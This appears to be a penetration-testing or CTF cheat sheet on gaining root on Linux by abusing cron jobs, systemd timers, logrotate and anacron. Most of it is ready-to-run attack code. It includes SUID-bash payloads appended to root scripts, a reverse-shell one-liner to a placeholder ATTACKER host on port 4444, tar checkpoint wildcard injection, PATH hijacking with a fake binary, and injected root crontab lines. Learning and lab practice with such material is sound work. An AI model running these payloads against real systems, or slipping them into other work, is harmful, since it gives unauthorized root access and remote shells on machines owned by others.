# Cron

Cron, anacron, and systemd timers run jobs on a schedule, often as root. If a job executes a script/config you can write, uses a wildcard you can abuse, or resolves a command through a writable PATH directory, you can escalate to root.

## Enumerate Scheduled Jobs

```bash
crontab -l 2>/dev/null
cat /etc/crontab 2>/dev/null
ls -la /etc/cron* /var/spool/cron* /var/spool/cron/crontabs 2>/dev/null
cat /etc/cron.d/* /etc/cron.daily/* /etc/cron.hourly/* 2>/dev/null
cat /etc/anacrontab 2>/dev/null
```

Systemd timers:

```bash
systemctl list-timers --all 2>/dev/null
systemctl list-units --type=service --all 2>/dev/null
find /etc/systemd/system /lib/systemd/system /usr/lib/systemd/system \
  -name '*.timer' -o -name '*.service' 2>/dev/null | head -n 100
```

Read the referenced unit or script:

```bash
systemctl cat backup.timer backup.service 2>/dev/null
cat /etc/systemd/system/backup.service 2>/dev/null
```

Look for absolute or relative commands in `ExecStart`, `ExecStartPre`, `ExecStop`, and `OnCalendar` schedules.

## Check Permissions

For every script, binary, config, and directory used by a job:

```bash
ls -la /path/to/script /path/to/dir
find /etc/cron* /var/spool/cron* /etc/systemd/system -writable 2>/dev/null
find / -name '*.sh' -writable 2>/dev/null | grep -Ev '^/(proc|sys|dev)' | head -n 100
```

A root cron job is exploitable when:

```text
the script it runs is writable by you
the directory containing a missing script is writable
a parent directory can be replaced or renamed
the script sources a config/helper from a writable path
the job runs a wildcard command in a directory you can write
a binary/command is resolved from a writable PATH directory
the cron spool or /etc/cron.d file is writable
```

## Writable Script Or Directory

Append a root shell payload to a script executed by root:

```bash
echo 'cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash' >> /opt/backup/run.sh
```

Wait for the next schedule, then:

```bash
/tmp/rootbash -p
id
```

Alternatives:

```bash
# Reverse shell one-liner
echo 'bash -i >& /dev/tcp/ATTACKER/4444 0>&1' >> /opt/backup/run.sh

# Copy flag to a readable place
echo 'cp /root/flag* /tmp/flag; chmod 644 /tmp/flag' >> /opt/backup/run.sh
```

If the file itself is not writable but its directory is, check whether cron calls a script that does not exist yet, or whether you can replace a file by renaming/deleting it. If a script is overwritten periodically, keep the payload short or overwrite it again in a loop.

## Wildcard Injection

When a root cron job runs a wildcard command in a directory you can write, filenames can be interpreted as command options.

Classic `tar` checkpoint injection:

```bash
# Cron runs something like:
# cd /opt/backups && tar -cf /tmp/backup.tar *

cd /opt/backups
echo 'cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash' > exploit.sh
chmod +x exploit.sh
touch -- '--checkpoint=1'
touch -- '--checkpoint-action=exec=sh exploit.sh'
```

When cron runs `tar -cf /tmp/backup.tar *`, the files named `--checkpoint=1` and `--checkpoint-action=exec=sh exploit.sh` become tar options and execute `exploit.sh` as root. Wait for the job, then run `/tmp/rootbash -p`.

Other tools with option-injection potential:

```text
rsync, chown, chmod, zip, 7z, find, tar
```

Look at the exact command in the crontab and check GTFOBins/HackTricks for that tool: useful options include `--checkpoint-action`, `-e`/`--rsh`, `--use-compress-program`, and `--preprocessor`. The option must be accepted by the tool and the filename must arrive as a separate argument via shell globbing.

## PATH Hijack

Cron jobs usually have a restricted PATH such as:

```text
/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin
```

If a job calls a command without an absolute path, and a directory earlier in that PATH is writable by you, drop a malicious executable with that command name there:

```bash
# Example: cron runs "backup --all" with PATH=/opt/tools:/usr/bin:/bin
ls -ld /opt/tools
printf '#!/bin/sh\ncp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash\n' > /opt/tools/backup
chmod +x /opt/tools/backup
```

The same trick works if the cron script itself changes PATH to include a writable directory (for example `.` or `/tmp`) before running a command. Check the script's PATH setup carefully; your own interactive `PATH` does not affect a root cron job.

## Writable Crontab Files

If you can write `/etc/crontab`, `/etc/cron.d/*`, or a root spool file, add a job directly. Cron files in `/etc/cron.d` need the user field:

```cron
* * * * * root cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash
```

System crontab (`/etc/crontab`) has the same format. A user crontab omits the user field:

```cron
* * * * * cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash
```

Check spool locations:

```text
/var/spool/cron/crontabs/root     Debian/Ubuntu
/var/spool/cron/root              RHEL/CentOS/Alpine
```

Cron may reject files with wrong ownership or permissions. If you can only append to an existing root crontab file, preserve its permissions and check whether the daemon reloads automatically (cron usually notices mtime changes).

## Systemd Timers And Services

Check the service triggered by each timer:

```bash
systemctl list-timers --all
cat /etc/systemd/system/*.timer 2>/dev/null
cat /etc/systemd/system/*.service 2>/dev/null
```

If the service's `ExecStart` points to a writable script, edit it and wait for the timer. Example:

```bash
grep -R "ExecStart" /etc/systemd/system /lib/systemd/system 2>/dev/null | head -n 50
ls -la /usr/local/bin /opt 2>/dev/null
```

Note that editing a `.service`/`.timer` unit file often requires `systemctl daemon-reload` as root to take effect. Editing the script/config named by an existing `ExecStart` does not require a reload.

Also check:

```bash
systemctl cat $(systemctl list-units --type=service --all --no-legend | awk '{print $1}') 2>/dev/null | less
```

Look for `ExecStartPre`, `ExecStartPost`, and scripts in `/usr/local/bin`, `/opt`, `/etc`, or user home directories.

## Discover Hidden Jobs With pspy

If no writable cron file is visible or the job is not in `/etc/cron*`, watch process creation for a minute or two without root using `pspy`:

```bash
curl -L https://github.com/DominicBreuker/pspy/releases/latest/download/pspy64 -o /tmp/pspy64
chmod +x /tmp/pspy64
/tmp/pspy64 -pf -i 1000
```

`pspy` shows commands run by other users (including root) and file events, which reveals:

```text
hidden cron jobs and exact command lines
custom scripts and their paths
directories used for backups/temp files
timers that only run on certain minutes
```

You can also poll manually:

```bash
while true; do ps auxww | grep -v grep | grep -E 'root|cron|backup'; sleep 1; done
```

## Logrotate And Anacron

Logrotate runs scripts from `postrotate`/`prerotate` blocks and is often triggered by cron/systemd:

```bash
ls -la /etc/logrotate.d /etc/logrotate.conf 2>/dev/null
cat /etc/logrotate.d/* 2>/dev/null
```

Check whether any logrotate config or script is writable, or whether a log path can be replaced with a symlink to a file you want to overwrite as root. Only test this in an authorized environment and watch for `logrotate` state/timing.

Anacron jobs live in `/etc/anacrontab` and `/etc/cron.daily`/`weekly`/`monthly`; check their permissions and the scripts they call. `updatedb`, `apt-daily`, `man-db`, and `certbot` timers are common hidden periodic jobs.

## Workflow

1. List user crontabs, `/etc/crontab`, `/etc/cron.*`, spool files, and systemd timers.
2. Check write permissions on every referenced script, config, parent directory, and PATH entry.
3. Run `pspy` to catch hidden root jobs and exact command lines.
4. If a script is writable, append a SUID-copy/root-shell payload and wait.
5. If a wildcard command runs in a writable directory, use tar checkpoint/option injection.
6. If a relative command resolves through writable PATH, plant a fake binary.
7. If a cron file/spool is writable, add a root job directly.
8. Verify with `id` or read the flag through a copied/SUID binary.

## References

- [HackTricks: Cron](https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html#cron-jobs)
- [PayloadsAllTheThings: Linux Privilege Escalation](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Linux%20Privilege%20Escalation)
- [GTFOBins: tar](https://gtfobins.github.io/gtfobins/tar/)
- [pspy](https://github.com/DominicBreuker/pspy)
- [HackTricks: Wildcards](https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/wildcards-spare-tricks.html)
